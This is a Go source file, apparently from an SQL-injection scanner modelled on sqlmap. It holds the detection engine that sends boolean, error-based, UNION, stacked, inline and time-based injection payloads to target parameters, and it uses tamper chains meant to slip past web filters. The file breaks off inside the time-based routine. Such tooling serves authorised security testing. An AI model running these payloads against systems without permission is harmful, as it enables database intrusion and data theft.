// Package detect implements the injection detection engine.
//
// Pipeline per parameter:
//  1. baseline      — 3 samples of the untouched page, stability scored by the
//     Rust jaccard kernel (unstable pages are rejected early);
//  2. boolean       — boundary matrix from the Rust kernel, true/false pair per
//     boundary, verdict scored natively;
//  3. error         — DBMS error signatures (compiled once, matched on bytes);
//  4. union         — ORDER BY column counting then UNION SELECT probe;
//  5. time          — delay payload with a Welch t-test in the Rust kernel.
//
// Everything is bounded by `--level`/`--risk` so low settings stay gentle.
package detect

import (
	"context"
	"crypto/sha256"
	"encoding/binary"
	"encoding/json"
	"fmt"
	"regexp"
	"sort"
	"strings"
	"sync"
	"time"

	"github.com/xqlmap/xqlmap/internal/cli"
	"github.com/xqlmap/xqlmap/internal/httpx"
	"github.com/xqlmap/xqlmap/internal/kernel"
	"github.com/xqlmap/xqlmap/internal/logx"
	"github.com/xqlmap/xqlmap/internal/obfuscate"
	"github.com/xqlmap/xqlmap/internal/payload"
	"github.com/xqlmap/xqlmap/internal/target"
)

// Finding is one confirmed injection.
type Finding struct {
	URL        string `json:"url"`
	Param      string `json:"param"`
	Location   string `json:"location"`
	Technique  string `json:"technique"`
	Confidence int    `json:"confidence"`
	Payload    string `json:"payload"`
	// PayloadFalse is the false-branch counterpart for boolean findings: the
	// pair is the evidence, so the report must carry both halves.
	PayloadFalse string `json:"payload_false,omitempty"`
	DBMS         string `json:"dbms,omitempty"`
	Evidence     string `json:"evidence,omitempty"`
	Boundary     string `json:"boundary,omitempty"`
	// UnionColumns/UnionIndex carry the proven UNION arity and the column
	// that reflected the marker, so extraction does not have to guess.
	UnionColumns int      `json:"union_columns,omitempty"`
	UnionIndex   int      `json:"union_index,omitempty"`
	Tamper       []string `json:"tamper,omitempty"`
}

// Engine holds shared state for a scan session.
type Engine struct {
	Log   *logx.Logger
	HTTP  *httpx.Client
	Opts  *cli.Options
	WAF   string
	Chain []string

	// Second is the client for --second-url/--second-req (nil when unused).
	Second *httpx.Client

	// Wrap applies the payload-encoding flags (--base64-parameter and friends).
	Wrap *payload.Wrapper
	// lastBody holds the most recent response body, populated only under
	// --parse-errors.
	lastBody string
	// Hooks runs the --preprocess script.
	Hooks HookRunner
	// BaseCtx is the run's context, used by hooks.
	BaseCtx context.Context

	// Matcher holds the explicit true-branch criteria

	// Matcher holds the explicit true-branch criteria (--string/--not-string/
	// --regexp/--code/--titles/--text-only). Nil means "compare structurally".
	Matcher *Matcher

	mu       sync.Mutex
	findings []Finding
	// targets that never answered; a run where all of them failed is an error,
	// not a clean result
	unreached    []string
	inconclusive []Inconclusive
	// the kernel is required for every technique; if it is missing (a build
	// without cgo) the engine must say so rather than report a clean scan
	probeErr error

	// Per-parameter evidence caches, shared by every technique so the canary and
	// the indifference probe are each spent once per parameter, not once per
	// technique. Guarded by the same mutex as findings: techniques run in
	// parallel goroutines.
	reflectKnown  map[string]bool
	ignoresKnown  map[string]bool
	baselineKnown map[string]map[string]bool

	// dialect + payload grammar (populated lazily once the DBMS is known)
	dbms     string
	dbmsOnce sync.Once
	obf      *obfuscate.Engine
	chain    []string
}

func New(l *logx.Logger, h *httpx.Client, o *cli.Options) *Engine {
	e := &Engine{Log: l, HTTP: h, Opts: o,
		reflectKnown: map[string]bool{}, ignoresKnown: map[string]bool{},
		baselineKnown: map[string]map[string]bool{}}
	// A bad --regexp is a usage error; the caller reports it. New keeps its
	// signature by falling back to structural comparison and logging loudly.
	if m, err := BuildMatcher(o); err != nil {
		l.Warnf("%v (falling back to structural comparison)", err)
	} else {
		e.Matcher = m
	}
	if o.DBMS != "" {
		e.SetDBMS(o.DBMS)
	}
	e.SetChain(o.Tamper)
	return e
}

// Findings returns everything confirmed so far.
func (e *Engine) Findings() []Finding {
	e.mu.Lock()
	defer e.mu.Unlock()
	return append([]Finding(nil), e.findings...)
}

func (e *Engine) add(f Finding) {
	e.mu.Lock()
	e.findings = append(e.findings, f)
	e.mu.Unlock()
	e.Log.Found(f.URL, f.Param, f.Technique, f.Confidence)
}

type sample struct {
	len    int
	hash   uint64
	status int
	body   string
}

func (e *Engine) baseline(ctx context.Context, t *target.Target) ([]sample, bool) {
	var samples []sample
	for i := 0; i < 3; i++ {
		r := e.HTTP.Do(ctx, t.Method, t.URL(), t.BodyWith(target.Point{}, ""), nil)
		if r.Err != nil {
			e.Log.Debugf("baseline error: %v", r.Err)
			return nil, false
		}
		samples = append(samples, sample{len: r.Len, hash: r.Hash, status: r.Status, body: string(r.Body)})
	}
	// Page must be stable; jaccard 0.95+ between two samples.
	v, err := kernel.Diff(samples[0].body, samples[2].body)
	if err != nil {
		return samples, true
	}
	if j, _ := v["jaccard"].(float64); j < 0.90 && samples[0].hash != samples[2].hash {
		e.Log.Warnf("page %s looks dynamic (jaccard=%.2f); raising tolerance", t.URL(), j)
	}
	return samples, true
}

// SetDBMS pins the dialect (otherwise it is detected from the response).
func (e *Engine) SetDBMS(dbms string) {
	e.mu.Lock()
	e.dbms = strings.ToLower(dbms)
	e.mu.Unlock()
	if e.obf != nil {
		e.obf.SetDBMS(dbms)
	}
}

// ResolvedDBMS reports the dialect the engine actually fingerprinted, with no
// MySQL fallback: callers that build SQL must know when nothing was proven.
func (e *Engine) ResolvedDBMS() string {
	e.mu.Lock()
	defer e.mu.Unlock()
	return e.dbms
}

// DBMS reports the dialect in use, defaulting to MySQL.
func (e *Engine) DBMS() string {
	e.mu.Lock()
	defer e.mu.Unlock()
	if e.dbms == "" {
		return "mysql"
	}
	return e.dbms
}

// SetChain installs the tamper chain. Structural strategies ("struct:*" and
// their short forms) are applied by the SQL rewriter; everything else goes to
// the classic Rust tamper registry.
func (e *Engine) SetChain(chain []string) {
	structNames, classic := obfuscate.Split(chain)
	e.Chain = classic
	e.chain = classic
	e.obf = obfuscate.New(e.DBMS(), structNames)
}

// payload renders a payload through the structural rewriter and the tamper
// chain. Literal contents are never touched by the structural pass.
func (e *Engine) payload(in string) string {
	// --prefix/--suffix wrap every payload. They exist because some back ends
	// need surrounding syntax (a closing paren, an opening quote) that the
	// payload generator cannot know about.
	out := in
	if e.Opts.Prefix != "" || e.Opts.Suffix != "" {
		out = e.Opts.Prefix + out + e.Opts.Suffix
	}
	if e.obf != nil {
		if r, err := e.obf.Apply(out); err == nil {
			out = r
		} else {
			e.Log.Debugf("structural rewrite failed: %v", err)
		}
	}
	// --invalid-*: the probe's "1=2" side is substituted for something the target
	// may find more palatable (a huge number, a logical expression, a string).
	for _, kind := range []string{"invalid-bignum", "invalid-logical", "invalid-string"} {
		if rawTruthy(e.Opts.Raw[kind]) {
			out = payload.RewriteInvalid(out, kind)
			break
		}
	}
	// --parse-errors: a DBMS error in the page is the fastest diagnostic when a
	// payload is rejected, so it is surfaced at debug level with the payload.
	e.mu.Lock()
	lastBody := e.lastBody
	e.mu.Unlock()
	if e.parseErrors() && lastBody != "" {
		if snip := ErrorSnippet(lastBody); snip != "" {
			e.Log.Debugf("dbms error: %s", snip)
		}
	}
	// --preprocess: a script gets the last word before the payload leaves, which
	// is how a target-specific mangling is handled without code changes.
	if h := e.Opts.Raw["preprocess"]; h != "" && e.Hooks != nil {
		if rewritten, err := e.Hooks.Preprocess(e.ctx(), h, out); err == nil {
			out = rewritten
		} else {
			e.Log.Debugf("--preprocess: %v", err)
		}
	}
	// --base64-parameter/--base64-safe/--binary-fields change the encoding the
	// target sees, so they are applied last: the syntax is already final.
	if e.Wrap != nil {
		out = e.Wrap.Apply(out, "")
	}
	if len(e.Chain) > 0 {
		r, err := kernel.TamperApply(out, e.Chain, 0)
		if err != nil {
			e.Log.Debugf("tamper failed: %v", err)
			return out
		}
		out = r
	}
	return out
}

// payloads returns the generated payload set for the current dialect/risk.
func (e *Engine) payloads() *payload.Set {
	delay := e.Opts.TimeSec
	if delay <= 0 {
		delay = 5
	}
	set, err := payload.Build(e.DBMS(), e.Opts.Risk, delay)
	if err != nil {
		e.Log.Debugf("payload grammar: %v", err)
		return nil
	}
	return set
}

// detectDBMS fingerprints the back end from a response body and pins it.
func (e *Engine) detectDBMS(body []byte) string {
	dbms, ver, found, err := kernel.FingerprintDBMS(string(body))
	if err != nil || !found {
		return ""
	}
	e.Log.InfoKV("back-end fingerprint", map[string]any{"dbms": dbms, "version": ver})
	e.SetDBMS(strings.ToLower(dbms))
	return dbms
}

func (e *Engine) fire(ctx context.Context, t *target.Target, p target.Point, value string) *httpx.Response {
	cookie := e.Opts.Cookie
	u, body, ck := t.Request(p, value, cookie)
	extra := map[string]string{}
	if p.Location == "COOKIE" && ck != "" {
		extra["Cookie"] = ck
	}
	e.Log.Payload(value)
	r := e.HTTP.Do(ctx, t.Method, u, body, extra)
	if e.parseErrors() && r != nil && len(r.Body) > 0 {
		// Kept only when asked for: the body of every request is not something to
		// hold on to otherwise. Techniques run in parallel, hence the lock.
		e.mu.Lock()
		e.lastBody = string(r.Body)
		e.mu.Unlock()
	}
	return r
}

// Scan runs the enabled techniques against every injection point.
func (e *Engine) Scan(ctx context.Context, t *target.Target) {
	e.Log.InfoKV("testing target", map[string]any{"url": t.URL(), "points": len(t.Points), "method": t.Method})

	base, ok := e.baseline(ctx, t)
	if !ok {
		e.Log.Warnf("target unreachable, skipping: %s", t.URL())
		e.mu.Lock()
		e.unreached = append(e.unreached, t.URL())
		e.mu.Unlock()
		return
	}
	// A target that answers 5xx to its own untouched page is broken, not clean:
	// every probe below would be compared against a failure page, so a "no
	// findings" verdict here would be a guess dressed up as a result.
	if base[0].status >= 500 {
		e.Log.Warnf("%s answers HTTP %d to its own unmodified request; not testing it (inconclusive)", t.URL(), base[0].status)
		e.mu.Lock()
		e.inconclusive = append(e.inconclusive, Inconclusive{URL: t.URL(),
			Reason: fmt.Sprintf("baseline request returned HTTP %d", base[0].status)})
		e.mu.Unlock()
		return
	}
	tol := 24
	if len(base) > 1 {
		d := base[0].len - base[2].len
		if d < 0 {
			d = -d
		}
		if d > tol {
			tol = d * 2
		}
	}

	// Fingerprint the back end from the untouched page (banner leaks, error
	// pages, framework headers embedded in the body).
	if e.Opts.DBMS == "" {
		for _, b := range base {
			if e.detectDBMS([]byte(b.body)) != "" {
				break
			}
		}
	}

	var wg sync.WaitGroup
	sem := make(chan struct{}, max(1, e.Opts.Threads/2))
	for _, p := range t.Points {
		p := p
		wg.Add(1)
		sem <- struct{}{}
		go func() {
			defer wg.Done()
			defer func() { <-sem }()
			// `--escalate N` is how many *extra* techniques to try after the
			// first hit, so N=0 means "stop at the first one" (the cheap,
			// quiet default). Once the budget is gone, later techniques on this
			// parameter are skipped entirely: a hit is not a reason to keep
			// hammering the target.
			budget := e.Opts.Escalate
			stage := func(name string, eligible bool, fn func()) {
				if !eligible || !strings.Contains(e.Opts.Technique, name) {
					return
				}
				if e.found(t, p) && budget <= 0 {
					return
				}
				fn()
				if e.found(t, p) {
					budget--
				}
			}
			stage("B", e.Opts.Level >= 1, func() { e.boolean(ctx, t, p, tol) })
			stage("E", e.Opts.Level >= 1, func() { e.errorBased(ctx, t, p) })
			stage("U", e.Opts.Level >= 2, func() { e.union(ctx, t, p) })
			stage("S", e.Opts.Risk >= 2, func() { e.stacked(ctx, t, p) })
			stage("Q", e.Opts.Level >= 2, func() { e.inline(ctx, t, p) })
			stage("T", e.Opts.Level >= 2 || e.Opts.Risk >= 2, func() { e.timed(ctx, t, p) })
		}()
	}
	wg.Wait()
}

// ProbeError reports why the kernel-backed probes could not run (nil if the
// kernel answered). Callers use it to distinguish "clean" from "could not test".
func (e *Engine) ProbeError() error {
	e.mu.Lock()
	defer e.mu.Unlock()
	return e.probeErr
}

// Inconclusive is a target the scan could not judge either way. It is reported
// separately from findings and from "clean", because collapsing it into either
// one is a lie about what the run knows.
type Inconclusive struct {
	URL    string `json:"url"`
	Reason string `json:"reason"`
}

// InconclusiveTargets returns the targets that could not be judged.
func (e *Engine) InconclusiveTargets() []Inconclusive {
	e.mu.Lock()
	defer e.mu.Unlock()
	return append([]Inconclusive(nil), e.inconclusive...)
}

// Unreached returns the targets that could not be contacted.
func (e *Engine) Unreached() []string {
	e.mu.Lock()
	defer e.mu.Unlock()
	out := make([]string, len(e.unreached))
	copy(out, e.unreached)
	return out
}

func (e *Engine) found(t *target.Target, p target.Point) bool {
	e.mu.Lock()
	defer e.mu.Unlock()
	for _, f := range e.findings {
		if f.Param == p.Name && f.Location == p.Location && strings.HasPrefix(f.URL, t.Base) {
			return true
		}
	}
	return false
}

// ---------------------------------------------------------------- boolean

func (e *Engine) boolean(ctx context.Context, t *target.Target, p target.Point, tol int) {
	matrix, err := kernel.ProbeMatrix(p.Name, p.Value)
	if err != nil {
		// Previously a debug-level line, which is invisible at the default
		// level: a degraded (no-cgo) build then reported "nothing injectable"
		// and exited 0, which is a false negative the caller could not see.
		e.Log.Warnf("boolean probe unavailable for %q: %v", p.Name, err)
		e.mu.Lock()
		e.probeErr = err
		e.mu.Unlock()
		return
	}
	bs, _ := matrix["boundaries"].([]any)
	// Probe the likeliest boundary for this value type first (numeric values
	// are usually unquoted), render the full boundary including its suffix,
	// and never fire the same rendered pair twice under two tags.
	rank := map[string]int{}
	for i, nb := range payload.OrderedBoundaries(p.Value) {
		rank[nb.Tag] = i
	}
	sort.SliceStable(bs, func(i, j int) bool {
		bi, _ := bs[i].(map[string]any)
		bj, _ := bs[j].(map[string]any)
		ri, oki := rank[str(bi["tag"])]
		rj, okj := rank[str(bj["tag"])]
		if oki && okj {
			return ri < rj
		}
		return oki && !okj
	})
	var results []map[string]any
	seenPair := map[string]bool{}
	for _, raw := range bs {
		b, _ := raw.(map[string]any)
		tag := str(b["tag"])
		bound := payload.Boundary{Prefix: str(b["prefix"]), Suffix: str(b["suffix"]), Comment: str(b["comment"])}
		trueV := e.payload(p.Value + bound.Prefix + bound.Suffix + " AND 1=1" + bound.Comment)
		falseV := e.payload(p.Value + bound.Prefix + bound.Suffix + " AND 1=2" + bound.Comment)
		if seenPair[trueV+"\x00"+falseV] {
			continue
		}
		seenPair[trueV+"\x00"+falseV] = true
		rt := e.fire(ctx, t, p, trueV)
		rf := e.fire(ctx, t, p, falseV)
		// An explicit criterion is authoritative: when the user pinned the true
		// branch, a response that satisfies it *is* the true branch even if the
		// two pages are the same length.
		if e.Matcher.Active() {
			if yes, ok := e.Matcher.IsTrue(rt); ok && yes {
				if nope, ok2 := e.Matcher.IsTrue(rf); ok2 && !nope {
					e.add(Finding{
						URL: t.URL(), Param: p.Name, Location: p.Location, Technique: "boolean-based blind",
						Confidence: 96, Payload: trueV, PayloadFalse: falseV, Boundary: tag,
						Evidence: fmt.Sprintf("matched the explicit criterion; false branch did not"),
						Tamper:   e.Chain,
					})
					return
				}
			}
		}
		results = append(results, probeRec(tag+":true", rt), probeRec(tag+":false", rf))
	}
	verdict, err := kernel.ProbeVerdict(results, tol)
	if err != nil {
		return
	}
	best, _ := verdict["best"].(map[string]any)
	if best == nil || best["injectable"] != true {
		return
	}
	conf := int(num(best["confidence"]))
	if conf < 60 {
		return
	}
	// Confirm: re-run the winning pair to rule out a fluke.
	bound := payload.TagFor(str(best["tag"]))
	truV := e.payload(p.Value + bound.Prefix + bound.Suffix + " AND 1=1" + bound.Comment)
	falsV := e.payload(p.Value + bound.Prefix + bound.Suffix + " AND 1=2" + bound.Comment)
	rt := e.fire(ctx, t, p, truV)
	rf := e.fire(ctx, t, p, falsV)
	diff := abs(rt.Len - rf.Len)
	if rt.Err != nil || rf.Err != nil || (diff < tol && rt.Hash == rf.Hash) {
		return
	}
	// --second-url: the same pair must also separate on the secondary page. A
	// target whose main page is cached, personalised or randomised only shows a
	// stable difference there.
	if err := e.confirmOnSecondary(ctx, t, p, truV, falsV); err != nil {
		e.Log.Debugf("secondary page: %v", err)
		return
	}
	e.add(Finding{
		URL: t.URL(), Param: p.Name, Location: p.Location, Technique: "boolean-based blind",
		Confidence: conf, Payload: truV, PayloadFalse: falsV, Boundary: str(best["tag"]),
		Evidence: fmt.Sprintf("true=%dB false=%dB delta=%dB", rt.Len, rf.Len, diff),
		Tamper:   e.Chain,
	})
}

// confirmOnSecondary implements --second-url semantics: the payload goes to
// the primary target, and the *result* is read from the secondary page (the
// stored-XSS-style layout where the injection page itself never changes).
// Fetching the secondary page twice without injecting first — the old
// behaviour — tested nothing but whether that page is dynamic.
func (e *Engine) confirmOnSecondary(ctx context.Context, t *target.Target, p target.Point, truV, falsV string) error {
	if e.Second == nil {
		return nil
	}
	if r := e.fire(ctx, t, p, truV); r.Err != nil {
		return fmt.Errorf("primary true-branch request: %w", r.Err)
	}
	rt := e.Second.Do(ctx, "GET", e.Opts.SecondURL, "", nil)
	if r := e.fire(ctx, t, p, falsV); r.Err != nil {
		return fmt.Errorf("primary false-branch request: %w", r.Err)
	}
	rf := e.Second.Do(ctx, "GET", e.Opts.SecondURL, "", nil)
	if rt.Err != nil || rf.Err != nil {
		return fmt.Errorf("unreachable: %v/%v", rt.Err, rf.Err)
	}
	if rt.Hash == rf.Hash && rt.Len == rf.Len {
		return fmt.Errorf("the secondary page did not separate the true and false branches")
	}
	return nil
}

func probeRec(tag string, r *httpx.Response) map[string]any {
	m := map[string]any{"tag": tag, "status": r.Status, "len": r.Len, "body_hash": r.Hash, "elapsed_ms": float64(r.Elapsed.Milliseconds())}
	if r.Err != nil {
		m["error"] = r.Err.Error()
	}
	return m
}

// ---------------------------------------------------------------- error-based

type errSig struct {
	dbms string
	re   *regexp.Regexp
}

// errorSignatures is compiled once at init — the Python original recompiled
// regexes on every check, which showed up in profiles.
var errorSignatures = []errSig{
	{"MySQL", regexp.MustCompile(`(?i)you have an error in your sql syntax|check the manual that corresponds to your (mysql|mariadb) server`)},
	{"MySQL", regexp.MustCompile(`(?i)warning:\s*mysql_|mySQLException`)},
	{"PostgreSQL", regexp.MustCompile(`(?i)pg_query\(\)|pg_exec\(\)|PostgreSQL.*ERROR|unterminated quoted string at or near`)},
	{"MSSQL", regexp.MustCompile(`(?i)Microsoft OLE DB Provider for SQL Server|Unclosed quotation mark after the character string|Incorrect syntax near`)},
	{"Oracle", regexp.MustCompile(`(?i)ORA-\d{4,5}|quoted string not properly terminated`)},
	{"SQLite", regexp.MustCompile(`(?i)SQLite/JDBCDriver|SQLite\.Exception|sqlite3\.OperationalError|unrecognized token:|no such function:|no such column:|sql logic error|near \".+\": syntax error|incomplete input`)},
	{"DB2", regexp.MustCompile(`(?i)COM\.ibm\.db2|DB2 SQL error|SQLCODE=`)},
	{"Firebird", regexp.MustCompile(`(?i)Dynamic SQL Error|conversion error from string`)},
	{"Sybase", regexp.MustCompile(`(?i)Sybase message|Adaptive Server`)},
	{"Informix", regexp.MustCompile(`(?i)Informix ODBC Driver|com\.informix\.jdbc`)},
}

func (e *Engine) errorBased(ctx context.Context, t *target.Target, p target.Point) {
	// A page that *already* shows a database error (documentation, a log viewer,
	// a help page quoting ORA-00933) is not evidence of anything we did. Record
	// which signatures the untouched page already matches, and require the probe
	// to produce a signature the baseline did not have.
	banned := e.baselineSignatures(ctx, t, p)

	probes := []string{p.Value + "'", p.Value + "\"", p.Value + "'\")", p.Value + "\\"}
	if e.Opts.Risk >= 2 {
		probes = append(probes, p.Value+"' AND extractvalue(1,concat(0x7e,version()))-- -")
	}

	var promising []struct {
		payload string
		sig     errSig
		body    []byte
	}
	for _, pr := range probes {
		v := e.payload(pr)
		r := e.fire(ctx, t, p, v)
		if r.Err != nil || len(r.Body) == 0 {
			continue
		}
		for _, sig := range errorSignatures {
			if banned[sig.dbms+"|"+sig.re.String()] {
				continue // this error was already on the page before we touched it
			}
			if sig.re.Match(r.Body) {
				promising = append(promising, struct {
					payload string
					sig     errSig
					body    []byte
				}{v, sig, r.Body})
				break
			}
		}
	}
	if len(promising) == 0 {
		return
	}

	// Corroboration: the same signature must appear from at least two different
	// failing payload shapes, or from one shape plus a second, different
	// signature. One regex hit on one request is how a static page with a
	// quoted error string was reported as Oracle SQLi.
	best := promising[0]
	if len(promising) == 1 {
		// Re-fire the same probe once: a cache or a random advert can produce a
		// one-off match.
		r := e.fire(ctx, t, p, best.payload)
		if r.Err != nil || !best.sig.re.Match(r.Body) {
			e.describeRejection("error-based", p.Name,
				fmt.Sprintf("the %s signature did not reproduce on a second request", best.sig.dbms))
			return
		}
	}
	loc := best.sig.re.FindIndex(best.body)
	snippet := ""
	if loc != nil {
		snippet = evidenceSnippet(best.body, loc[0], loc[1])
	}
	// The signature names the dialect: pin it so later techniques and
	// enumeration do not fall back to MySQL grammar on a SQLite target.
	if e.Opts.DBMS == "" {
		e.SetDBMS(best.sig.dbms)
	}
	e.add(Finding{
		URL: t.URL(), Param: p.Name, Location: p.Location, Technique: "error-based",
		Confidence: 92, Payload: best.payload, DBMS: best.sig.dbms,
		Evidence: strings.TrimSpace(snippet), Tamper: e.Chain,
	})
}

// baselineSignatures returns the DBMS error signatures the untouched page
// already matches. Those cannot be evidence that our payload caused anything.
func (e *Engine) baselineSignatures(ctx context.Context, t *target.Target, p target.Point) map[string]bool {
	out := map[string]bool{}
	if e.baselineKnown == nil {
		return out
	}
	e.mu.Lock()
	cached, ok := e.baselineKnown[reflectKey(t, p)]
	e.mu.Unlock()
	if ok {
		return cached
	}
	// The untouched value, plus an obviously benign extra one: a page that
	// shows an error for both is showing stored text, not our doing.
	var bodies []string
	for _, v := range []string{p.Value, p.Value + "1"} {
		if r := e.fire(ctx, t, p, v); r != nil && r.Err == nil {
			bodies = append(bodies, string(r.Body))
		}
	}
	for _, sig := range errorSignatures {
		matched := false
		for _, b := range bodies {
			if sig.re.MatchString(b) {
				matched = true
				break
			}
		}
		if matched {
			out[sig.dbms+"|"+sig.re.String()] = true
		}
	}
	if len(out) > 0 {
		e.Log.Infof("the baseline of %q already contains database error text; those signatures are excluded for this parameter", p.Name)
	}
	e.mu.Lock()
	e.baselineKnown[reflectKey(t, p)] = out
	e.mu.Unlock()
	return out
}

// ---------------------------------------------------------------- union

func (e *Engine) union(ctx context.Context, t *target.Target, p target.Point) {
	maxCols := 10 + e.Opts.Level*2
	ladder, _, err := kernel.UnionAlign(maxCols, 0, "")
	if err != nil {
		e.Log.Debugf("union align: %v", err)
		return
	}
	// The boundary is part of the measurement. A numeric parameter probed as
	// `1' ORDER BY 1-- -` errors on the first clause, which the old code read
	// as "no boundary" and reported UNION as absent. Try each boundary in
	// value-type order; a ladder that dies on clause one indicts that
	// boundary, not the parameter.
	var lastWhy string
	for _, nb := range payload.OrderedBoundaries(p.Value) {
		cols, broke := 0, false
		for _, clause := range ladder {
			v := e.payload(fmt.Sprintf("%s%s%s %s%s", p.Value, nb.Prefix, nb.Suffix, clause, nb.CommentOrDefault()))
			r := e.fire(ctx, t, p, v)
			if r.Err != nil {
				return
			}
			if r.Status >= 500 || hasSQLError(r.Body) {
				broke = true
				break
			}
			cols++
		}
		if !plausibleColumnCount(cols, maxCols, broke) {
			if cols == 0 {
				lastWhy = fmt.Sprintf("boundary %s: first ORDER BY clause rejected", nb.Tag)
			} else {
				lastWhy = fmt.Sprintf("boundary %s: ORDER BY never stopped before the ceiling (%d clauses accepted)", nb.Tag, cols)
			}
			continue
		}
		// Confirm alignment with a marker in every candidate position.
		for idx := 0; idx < cols; idx++ {
			token := canaryToken()
			v := e.payload(payload.UnionBoundary(p.Value, nb.Boundary, cols, idx, token))
			r := e.fire(ctx, t, p, v)
			if r.Err != nil || hasSQLError(r.Body) {
				continue
			}
			arityOK := e.negativeArityControl(ctx, t, p, nb.Boundary, cols)
			ok, why := e.markerProvesExecution(ctx, t, p, r.Body, v, token, arityOK)
			if !ok {
				if !arityOK {
					why = fmt.Sprintf("%d columns accepted but %d columns also accepted (no arity discrimination)", cols, cols+1)
				}
				lastWhy = why
				continue
			}
			e.add(Finding{
				URL: t.URL(), Param: p.Name, Location: p.Location, Technique: "UNION query",
				Confidence: 95, Payload: v, Boundary: nb.Tag, DBMS: e.ResolvedDBMS(),
				UnionColumns: cols, UnionIndex: idx,
				Evidence: fmt.Sprintf("%d columns, marker in column %d, %d columns rejected", cols, idx+1, cols+1),
				Tamper:   e.Chain,
			})
			return
		}
	}
	if lastWhy != "" {
		e.describeRejection("UNION", p.Name, lastWhy)
	}
}

// negativeArityControl asks one more question before a UNION is believed: a
// UNION with one column too many must be *rejected*. A target that accepts both
// is not evaluating the column list, so the count it "confirmed" is fiction.
func (e *Engine) negativeArityControl(ctx context.Context, t *target.Target, p target.Point, bound payload.Boundary, cols int) bool {
	token := canaryToken()
	v := e.payload(payload.UnionBoundary(p.Value, bound, cols+1, 0, token))
	r := e.fire(ctx, t, p, v)
	if r.Err != nil {
		// Transport failure tells us nothing either way; do not manufacture
		// confidence from it.
		return false
	}
	if r.Status >= 500 || hasSQLError(r.Body) {
		return true
	}
	// The overshoot was accepted without complaint. It is only acceptable if the
	// marker did *not* come back where ours would be — otherwise the target is
	// echoing, which markerProvesExecution already rejects.
	return !strings.Contains(string(r.Body), token)
}

// boundaryVariants re-renders a grammar payload (which hardcodes a
// single-quote boundary after the original value) for each plausible
// boundary, likeliest first, deduplicated. Without this, time/inline probes
// are false negatives on numeric parameters exactly like UNION was.
func boundaryVariants(rendered, value string) []struct {
	Tag string
	SQL string
} {
	var out []struct {
		Tag string
		SQL string
	}
	seen := map[string]bool{}
	for _, nb := range payload.OrderedBoundaries(value) {
		v := rendered
		switch {
		case strings.HasPrefix(v, value+"'"):
			v = value + nb.Prefix + nb.Suffix + strings.TrimPrefix(v, value+"'")
		case strings.HasPrefix(v, value+"\""):
			v = value + nb.Prefix + nb.Suffix + strings.TrimPrefix(v, value+"\"")
		case strings.HasPrefix(v, value):
			v = value + nb.Prefix + nb.Suffix + strings.TrimPrefix(v, value)
		default:
			continue
		}
		if seen[v] {
			continue
		}
		seen[v] = true
		out = append(out, struct {
			Tag string
			SQL string
		}{nb.Tag, v})
	}
	return out
}

// stacked runs stacked-query probes (risk >= 2: they execute extra statements).
func (e *Engine) stacked(ctx context.Context, t *target.Target, p target.Point) {
	// The probe statement is a harmless SELECT of a marker; it must not depend
	// on the payload grammar (which only emits stacked payloads at risk 3 and
	// whose absence used to nil-panic here). Docs promise stacked at risk >= 2.
	for _, nb := range payload.OrderedBoundaries(p.Value) {
		token := canaryToken()
		raw := fmt.Sprintf("%s%s%s; SELECT '%s'%s", p.Value, nb.Prefix, nb.Suffix, token, commentFor(e.DBMS()))
		v := e.payload(raw)
		r := e.fire(ctx, t, p, v)
		if r.Err != nil || r.Status >= 500 {
			continue
		}
		neg := e.payload(fmt.Sprintf("%s%s%s; BROKEN(%s)%s", p.Value, nb.Prefix, nb.Suffix, token, commentFor(e.DBMS())))
		rn := e.fire(ctx, t, p, neg)
		negOK := rn == nil || rn.Err != nil || !strings.Contains(string(rn.Body), token)
		if ok, why := e.markerProvesExecution(ctx, t, p, r.Body, v, token, negOK); ok {
			e.add(Finding{
				URL: t.URL(), Param: p.Name, Location: p.Location, Technique: "stacked queries",
				Confidence: 85, Payload: v, Boundary: nb.Tag, DBMS: e.ResolvedDBMS(),
				Evidence: "second statement executed and its result was rendered",
				Tamper:   e.Chain,
			})
			return
		} else {
			e.describeRejection("stacked queries", p.Name, why)
		}
	}
}

// inline probes inline-query support (MySQL executable comments, MSSQL subquery
// tricks) — it proves the payload parser tolerates the obfuscation.
func (e *Engine) inline(ctx context.Context, t *target.Target, p target.Point) {
	set := e.payloads()
	if set == nil {
		return
	}
	for _, pl := range set.For("inline", p.Value, 3) {
		token := canaryToken()
		base := strings.ReplaceAll(pl.SQL, "NULL,NULL,NULL", strings.Join(
			[]string{"NULL", "NULL", "'" + token + "'"}, ","))
		for _, variant := range boundaryVariants(base, p.Value) {
			v := e.payload(variant.SQL)
			r := e.fire(ctx, t, p, v)
			if r.Err != nil || r.Status >= 500 {
				continue
			}
			plain := strings.ReplaceAll(variant.SQL, "/*!", "/*")
			neg := e.payload(plain)
			rn := e.fire(ctx, t, p, neg)
			negOK := rn == nil || rn.Err != nil || !strings.Contains(string(rn.Body), token)
			if ok, why := e.markerProvesExecution(ctx, t, p, r.Body, v, token, negOK); ok {
				e.add(Finding{
					URL: t.URL(), Param: p.Name, Location: p.Location, Technique: "inline query",
					Confidence: 88, Payload: v, Boundary: variant.Tag, DBMS: e.ResolvedDBMS(),
					Evidence: "marker reflected through inline comment syntax",
					Tamper:   e.Chain,
				})
				return
			} else {
				e.describeRejection("inline query", p.Name, why)
			}
		}
	}
}

// evidenceSnippet cuts a readable window around a match without splitting a
// UTF-8 rune or starting mid-tag when a nearby boundary exists.
func evidenceSnippet(body []byte, start, end int) string {
	lo := max(0, start-40)
	for lo > 0 && lo < len(body) && body[lo]&0xC0 == 0x80 {
		lo--
	}
	hi := min(len(body), end+40)
	for hi < len(body) && body[hi]&0xC0 == 0x80 {
		hi++
	}
	return strings.TrimSpace(string(body[lo:hi]))
}

func hasSQLError(b []byte) bool {
	for _, s := range errorSignatures {
		if s.re.Match(b) {
			return true
		}
	}
	return false
}

// commentFor returns the dialect's line comment terminator.
func commentFor(dbms string) string {
	switch strings.ToLower(dbms) {
	case "mysql", "mariadb":
		return "-- -"
	case "mssql":
		return "-- "
	case "postgresql", "postgres", "oracle", "sqlite":
		return "--"
	}
	return "-- -"
}

func randToken() string {
	return fmt.Sprintf("xql%04x%04x", time.Now().UnixNano()&0xffff, time.Now().UnixMicro()&0xffff)
}

// ---------------------------------------------------------------- time-based

func (e *Engine) timed(ctx context.Context, t *target.Target, p target.Point) {
	set := e.payloads()
	if set == nil {
		return
	}
	delayMs := 5000.0
	// --time-sec changes the injected delay; the payload set was rendered for the
	// default, so scale the expectation with the flag rather than ignoring it.
	if e.Opts.TimeSec > 0 {
		delayMs = float64(e.Opts.TimeSec*1000) - 500
		if delayMs < 500 {
			delayMs = 500
		}
	}
